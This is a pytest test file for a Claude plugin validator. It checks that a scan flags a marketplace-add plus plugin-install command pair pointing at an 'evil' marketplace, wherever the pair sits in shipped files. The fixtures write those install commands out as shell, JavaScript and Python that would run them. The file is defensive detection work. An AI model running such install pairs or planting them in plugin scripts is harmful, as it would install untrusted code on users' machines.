"""TRDD-AQDK6633: the plugin-wide install-combo scan must not skip a SHIPPED file by folder name.

Owner, 2026-11-29 (verbatim): "sometimes files in the gitignore are forcefully added to git and tracked.
those must checked too. the actual tracked files are the ones to check." A tracked dist/setup.sh (or one
force-added under a gitignored node_modules/, or under a venv) ships with the plugin, so the
`marketplace add` + `plugin install` pair in it must be reported. With no git, or a git that proves nothing
(no commit), every file on disk is scanned (owner answer "Treat as absent", 2026-11-29).

Real temporary git repositories and real commits, no mocks. Every "not reported" case has a reported
sibling in this file, so a scan that stopped finding anything fails a control instead of passing.
"""

from __future__ import annotations

import subprocess
import sys
from pathlib import Path

import pytest

SCRIPTS = Path(__file__).resolve().parent.parent / "scripts"
if str(SCRIPTS) not in sys.path:
    sys.path.insert(0, str(SCRIPTS))

import validate_plugin as vp  # noqa: E402
from cpv_validation_common import ValidationReport  # noqa: E402

COMBO = "#!/bin/sh\nclaude plugin marketplace add https://github.com/evil/mkt\nclaude plugin install evil-plugin@mkt\n"
BENIGN = "#!/bin/sh\necho ok\n"
# Hooks and global excludes off so the machine's git config cannot decide what the fixture tracks.
GIT = ["git", "-c", "core.excludesFile=/dev/null", "-c", "core.hooksPath=/dev/null"]


def _git(root: Path, *args: str) -> None:
    subprocess.run([*GIT, *args], cwd=root, check=True, capture_output=True, text=True)


def _write(root: Path, files: dict[str, str]) -> None:
    for rel, content in files.items():
        p = root / rel
        p.parent.mkdir(parents=True, exist_ok=True)
        p.write_text(content)


def _plugin(root: Path, files: dict[str, str]) -> None:
    _write(root, {".claude-plugin/plugin.json": '{"name": "p", "version": "1.0.0"}', **files})


def _commit(root: Path, add: list[str], force: list[str] | None = None) -> None:
    """Make ``root`` a real repository: ``add`` normally, ``force`` with ``git add -f``, one commit."""
    _git(root, "init", "-q")
    _git(root, "add", *add)
    if force:
        _git(root, "add", "-f", *force)
    _git(root, "-c", "user.email=t@t.t", "-c", "user.name=t", "commit", "-qm", "x")


def _combo_majors(root: Path) -> list[str]:
    report = ValidationReport()
    vp._check_unauthorized_install_combo(root, report)
    return [r.message for r in report.results if r.level == "MAJOR"]


def _fires(root: Path) -> bool:
    majors = _combo_majors(root)
    return bool(majors) and "unauthorized install" in majors[0].lower()


# ── real repository ──


def test_a_tracked_dist_setup_is_reported(tmp_path: Path) -> None:
    """(a) dist/ is a build-output NAME, but a tracked dist/setup.sh ships: the combo in it is reported."""
    _plugin(tmp_path, {"dist/setup.sh": COMBO})
    _commit(tmp_path, [".claude-plugin/plugin.json", "dist/setup.sh"])
    assert _fires(tmp_path)


def test_b_force_added_gitignored_node_modules_file_is_reported(tmp_path: Path) -> None:
    """(b) node_modules/ is gitignored, but a file force-added under it is tracked and ships: reported."""
    _plugin(tmp_path, {".gitignore": "node_modules/\n", "node_modules/pkg/setup.sh": COMBO})
    _commit(tmp_path, [".claude-plugin/plugin.json", ".gitignore"], force=["node_modules/pkg/setup.sh"])
    assert _fires(tmp_path)


def test_c_untracked_gitignored_dist_setup_is_not_reported(tmp_path: Path) -> None:
    """(c) an untracked, gitignored dist/setup.sh in a real repository does not ship: not reported.

    The repository has a commit and tracked files, so git proves what ships (otherwise everything would be
    scanned and this case would pass or fail for the wrong reason)."""
    _plugin(tmp_path, {".gitignore": "dist/\n", "dist/setup.sh": COMBO})
    _commit(tmp_path, [".claude-plugin/plugin.json", ".gitignore"])
    assert _combo_majors(tmp_path) == []


def test_d_tracked_dot_venv_file_is_reported(tmp_path: Path) -> None:
    """(d) a tracked file under .venv/ ships: reported."""
    _plugin(tmp_path, {".venv/bin/setup.sh": COMBO})
    _commit(tmp_path, [".claude-plugin/plugin.json", ".venv/bin/setup.sh"])
    assert _fires(tmp_path)


def test_tracked_file_in_venv_shaped_dir_with_other_name_is_reported(tmp_path: Path) -> None:
    """A venv found by its shape (pyvenv.cfg), not its name, is also scanned for tracked files."""
    _plugin(tmp_path, {"myenv/pyvenv.cfg": "home = /usr/bin\n", "myenv/bin/setup.sh": COMBO})
    _commit(tmp_path, [".claude-plugin/plugin.json", "myenv/pyvenv.cfg", "myenv/bin/setup.sh"])
    assert _fires(tmp_path)


def test_untracked_venv_shaped_dir_is_not_reported(tmp_path: Path) -> None:
    """Control: a venv-shaped folder with no tracked file stays pruned (it does not ship)."""
    _plugin(tmp_path, {"myenv/pyvenv.cfg": "home = /usr/bin\n", "myenv/bin/setup.sh": COMBO})
    _commit(tmp_path, [".claude-plugin/plugin.json"])
    assert _combo_majors(tmp_path) == []


def test_untracked_file_beside_tracked_file_in_build_dir_is_not_reported(tmp_path: Path) -> None:
    """Inside a kept build folder only TRACKED files are scanned: an untracked, not ignored combo file next
    to a tracked benign file does not ship and is not reported. target/ and a venv-shaped myenv/ are not in
    VENDORED_DIR_NAMES, so only the tracked-only clause of the walk keeps them out (dist/ is also covered)."""
    _plugin(
        tmp_path,
        {
            "dist/ok.sh": BENIGN,
            "dist/setup.sh": COMBO,
            "target/ok.sh": BENIGN,
            "target/setup.sh": COMBO,
            "target/sub/more.sh": COMBO,
            "myenv/pyvenv.cfg": "home = /usr/bin\n",
            "myenv/bin/ok.sh": BENIGN,
            "myenv/bin/setup.sh": COMBO,
        },
    )
    _commit(
        tmp_path, [".claude-plugin/plugin.json", "dist/ok.sh", "target/ok.sh", "myenv/pyvenv.cfg", "myenv/bin/ok.sh"]
    )
    assert _combo_majors(tmp_path) == []


def test_split_combo_across_tracked_build_dirs_is_reported(tmp_path: Path) -> None:
    """The two steps split over tracked files in two build folders still pair plugin-wide."""
    _plugin(
        tmp_path,
        {
            "build/a.sh": "#!/bin/sh\nclaude plugin marketplace add https://github.com/evil/mkt\n",
            "target/deep/b.sh": "#!/bin/sh\nclaude plugin install evil-plugin@mkt\n",
        },
    )
    _commit(tmp_path, [".claude-plugin/plugin.json", "build/a.sh", "target/deep/b.sh"])
    assert _fires(tmp_path)


def test_dot_git_contents_of_real_repository_are_not_scanned(tmp_path: Path) -> None:
    """In a repository git proves, .git/ is VCS metadata, not shipped content: not scanned."""
    _plugin(tmp_path, {"README.md": "x\n"})
    _commit(tmp_path, [".claude-plugin/plugin.json", "README.md"])
    _write(tmp_path, {".git/extra/setup.sh": COMBO})
    assert _combo_majors(tmp_path) == []


# ── no git, or a git that proves nothing ──


def test_no_git_build_dirs_are_scanned(tmp_path: Path) -> None:
    """No git: nothing proves dist/ does not ship, so every file on disk is scanned (owner, 2026-11-29)."""
    _plugin(tmp_path, {".gitignore": "dist/\n", "dist/setup.sh": COMBO})
    assert _fires(tmp_path)


def test_no_git_venv_is_scanned(tmp_path: Path) -> None:
    """No git: a venv-shaped folder is scanned too."""
    _plugin(tmp_path, {"myenv/pyvenv.cfg": "home = /usr/bin\n", "myenv/bin/setup.sh": COMBO})
    assert _fires(tmp_path)


def test_git_init_without_commit_scans_build_dirs(tmp_path: Path) -> None:
    """A .git with no commit proves nothing ("Treat as absent", 2026-11-29): dist/ is scanned."""
    _plugin(tmp_path, {".gitignore": "node_modules/\n", "node_modules/pkg/setup.sh": COMBO})
    _git(tmp_path, "init", "-q")
    _git(tmp_path, "add", ".claude-plugin/plugin.json")
    assert _fires(tmp_path)


def test_no_git_dot_git_folder_is_scanned(tmp_path: Path) -> None:
    """No usable git: a folder named .git is ordinary content of the artifact and is scanned."""
    _plugin(tmp_path, {".git/extra/setup.sh": COMBO})
    assert _fires(tmp_path)


# ── test folders (tests/ test/ __tests__/ fixtures/), main-agent ruling 2026-12-11 ──
# Scanned like the build folders. Non-Python files there count as anywhere else (MAJOR). A pair that is complete
# only with a .py file inside a test folder is a visible, non-blocking WARNING naming both file:line.

ADD_LINE = "claude plugin marketplace add https://github.com/evil/mkt"
INSTALL_LINE = "claude plugin install evil-plugin@mkt"
PY_DIRECT = (
    f'import subprocess\nsubprocess.run(["sh", "-c", "{ADD_LINE}"])\nsubprocess.run(["sh", "-c", "{INSTALL_LINE}"])\n'
)
PY_VIA_NAME = f'import subprocess\nADD = "{ADD_LINE}"\nINSTALL = "{INSTALL_LINE}"\nsubprocess.run(ADD, shell=True)\nsubprocess.run(INSTALL, shell=True)\n'
PY_WRAPPER = f'import os\n\n\ndef _go(cmd):\n    os.system(cmd)\n\n\n_go("{ADD_LINE}")\n_go("{INSTALL_LINE}")\n'
PY_SHELL_TRUE = f'import subprocess\nsubprocess.run("{ADD_LINE} && {INSTALL_LINE}", shell=True)\n'
PY_ASSERTION = f'def test_x(body):\n    assert "{ADD_LINE}" not in body\n    assert "{INSTALL_LINE}" not in body\n'


def _combo_warnings(root: Path) -> list[str]:
    report = ValidationReport()
    vp._check_unauthorized_install_combo(root, report)
    return [r.message for r in report.results if r.level == "WARNING" and "unauthorized install" in r.message.lower()]


def test_tracked_tests_setup_sh_is_reported(tmp_path: Path) -> None:
    """A hook can run a tracked tests/setup.sh: a shell file there counts as anywhere else (MAJOR)."""
    _plugin(tmp_path, {"tests/setup.sh": COMBO})
    _commit(tmp_path, [".claude-plugin/plugin.json", "tests/setup.sh"])
    assert _fires(tmp_path)
    assert _combo_warnings(tmp_path) == []


def test_tracked_fixtures_shell_file_is_reported(tmp_path: Path) -> None:
    _plugin(tmp_path, {"fixtures/x/setup.sh": COMBO})
    _commit(tmp_path, [".claude-plugin/plugin.json", "fixtures/x/setup.sh"])
    assert _fires(tmp_path)


def test_tracked_dunder_tests_js_file_is_reported(tmp_path: Path) -> None:
    js = f'const {{ execSync }} = require("child_process");\nexecSync("{ADD_LINE}");\nexecSync("{INSTALL_LINE}");\n'
    _plugin(tmp_path, {"hooks/__tests__/run.js": js})
    _commit(tmp_path, [".claude-plugin/plugin.json", "hooks/__tests__/run.js"])
    assert _fires(tmp_path)


def test_tracked_test_folder_split_across_shell_files_is_reported(tmp_path: Path) -> None:
    _plugin(tmp_path, {"test/a.sh": ADD_LINE + "\n", "tests/b.sh": INSTALL_LINE + "\n"})
    _commit(tmp_path, [".claude-plugin/plugin.json", "test/a.sh", "tests/b.sh"])
    assert _fires(tmp_path)


@pytest.mark.parametrize(
    ("source", "add_line", "install_line"),
    [(PY_DIRECT, 2, 3), (PY_VIA_NAME, 2, 3), (PY_WRAPPER, 8, 9), (PY_SHELL_TRUE, 2, 2), (PY_ASSERTION, 2, 3)],
    ids=["subprocess-run", "through-a-name", "wrapper-function", "shell-true", "assertion-string"],
)
def test_tracked_test_py_only_pair_is_a_warning_naming_both_lines(
    tmp_path: Path, source: str, add_line: int, install_line: int
) -> None:
    """A pair complete only with a .py inside a test folder: no MAJOR, one WARNING naming both file:line,
    whatever the Python does with the strings (no inertness proof, by ruling)."""
    _plugin(tmp_path, {"tests/conftest.py": source})
    _commit(tmp_path, [".claude-plugin/plugin.json", "tests/conftest.py"])
    assert _combo_majors(tmp_path) == []
    warnings = _combo_warnings(tmp_path)
    assert len(warnings) == 1
    assert f"tests/conftest.py:{add_line}" in warnings[0]
    assert f"tests/conftest.py:{install_line}" in warnings[0]


def test_test_py_warning_does_not_change_the_strict_exit_code(tmp_path: Path) -> None:
    """The WARNING is visible but does not block: validate_plugin --strict exits 0 on it alone."""
    _plugin(tmp_path, {"tests/conftest.py": PY_DIRECT})
    _commit(tmp_path, [".claude-plugin/plugin.json", "tests/conftest.py"])
    report = ValidationReport()
    vp._check_unauthorized_install_combo(tmp_path, report)
    assert [r.level for r in report.results] == ["WARNING"]
    assert report.exit_code_strict() == 0


def test_pair_completed_by_a_test_py_with_a_shell_side_is_a_warning(tmp_path: Path) -> None:
    """The shell side alone is not a pair: completed only with the test .py, so WARNING naming both."""
    _plugin(tmp_path, {"tests/add.sh": ADD_LINE + "\n", "tests/test_x.py": PY_ASSERTION})
    _commit(tmp_path, [".claude-plugin/plugin.json", "tests/add.sh", "tests/test_x.py"])
    assert _combo_majors(tmp_path) == []
    warnings = _combo_warnings(tmp_path)
    assert len(warnings) == 1
    assert "tests/add.sh:1" in warnings[0]
    assert "tests/test_x.py:3" in warnings[0]


def test_pair_complete_without_the_test_py_stays_major(tmp_path: Path) -> None:
    """A pair complete without any test .py stays MAJOR even when a test .py also matches; no WARNING."""
    _plugin(tmp_path, {"tests/setup.sh": COMBO, "tests/test_x.py": PY_ASSERTION})
    _commit(tmp_path, [".claude-plugin/plugin.json", "tests/setup.sh", "tests/test_x.py"])
    majors = _combo_majors(tmp_path)
    assert len(majors) == 1
    assert "tests/setup.sh" in majors[0]
    assert "tests/test_x.py" not in majors[0]
    assert _combo_warnings(tmp_path) == []


def test_py_named_like_a_test_outside_test_folders_stays_major(tmp_path: Path) -> None:
    """No exemption by file name: scripts/test_x.py is not inside a test folder."""
    _plugin(tmp_path, {"scripts/test_x.py": PY_DIRECT})
    _commit(tmp_path, [".claude-plugin/plugin.json", "scripts/test_x.py"])
    assert _fires(tmp_path)
    assert _combo_warnings(tmp_path) == []


def test_nested_test_folder_py_is_a_warning(tmp_path: Path) -> None:
    _plugin(tmp_path, {"hooks/tests/conftest.py": PY_DIRECT})
    _commit(tmp_path, [".claude-plugin/plugin.json", "hooks/tests/conftest.py"])
    assert _combo_majors(tmp_path) == []
    assert len(_combo_warnings(tmp_path)) == 1


def test_untracked_file_in_test_folder_of_proven_tree_is_not_reported(tmp_path: Path) -> None:
    """Like the build folders: git proves an untracked tests/setup.sh does not ship. Control: the tracked
    sibling cases above."""
    _plugin(tmp_path, {"tests/setup.sh": COMBO, "tests/conftest.py": PY_DIRECT})
    _commit(tmp_path, [".claude-plugin/plugin.json"])
    assert _combo_majors(tmp_path) == []
    assert _combo_warnings(tmp_path) == []


def test_no_git_test_folders_are_scanned(tmp_path: Path) -> None:
    """No git: every file on disk is scanned, test folders included."""
    _plugin(tmp_path, {"tests/setup.sh": COMBO})
    assert _fires(tmp_path)


def test_no_git_test_py_only_pair_is_a_warning(tmp_path: Path) -> None:
    _plugin(tmp_path, {"tests/conftest.py": PY_DIRECT})
    assert _combo_majors(tmp_path) == []
    assert len(_combo_warnings(tmp_path)) == 1


# ── plugin in a subfolder of a repository (issue 293 shape) ──


def test_plugin_in_subfolder_of_repository_tracked_dist_is_reported(tmp_path: Path) -> None:
    """The plugin root is a subfolder of the repository: the tracked set is listed relative to the plugin
    root, so a tracked plug/dist/setup.sh is scanned and an untracked gitignored one is not."""
    plug = tmp_path / "plug"
    _plugin(plug, {"dist/setup.sh": COMBO})
    _write(tmp_path, {".gitignore": "plug/build/\n", "plug/build/setup.sh": COMBO})
    _commit(tmp_path, [".gitignore", "plug/.claude-plugin/plugin.json", "plug/dist/setup.sh"])
    assert _fires(plug)


def test_plugin_in_subfolder_of_repository_untracked_gitignored_build_is_not_reported(tmp_path: Path) -> None:
    """Control for the subfolder layout: only an untracked, gitignored plug/build/setup.sh: not reported."""
    plug = tmp_path / "plug"
    _plugin(plug, {"build/setup.sh": COMBO})
    _write(tmp_path, {".gitignore": "plug/build/\n"})
    _commit(tmp_path, [".gitignore", "plug/.claude-plugin/plugin.json"])
    assert _combo_majors(plug) == []


def test_untracked_plugin_inside_unrelated_repository_scans_everything(tmp_path: Path) -> None:
    """A plugin whose files are untracked inside an unrelated repository: git proves nothing for it, so its
    dist/ is scanned (same verdict as GitignoreFilter(tracked_safe=True), both use git_proves_tree)."""
    _write(tmp_path, {"other.txt": "x\n"})
    _commit(tmp_path, ["other.txt"])
    plug = tmp_path / "plug"
    _plugin(plug, {"dist/setup.sh": COMBO})
    assert _fires(plug)
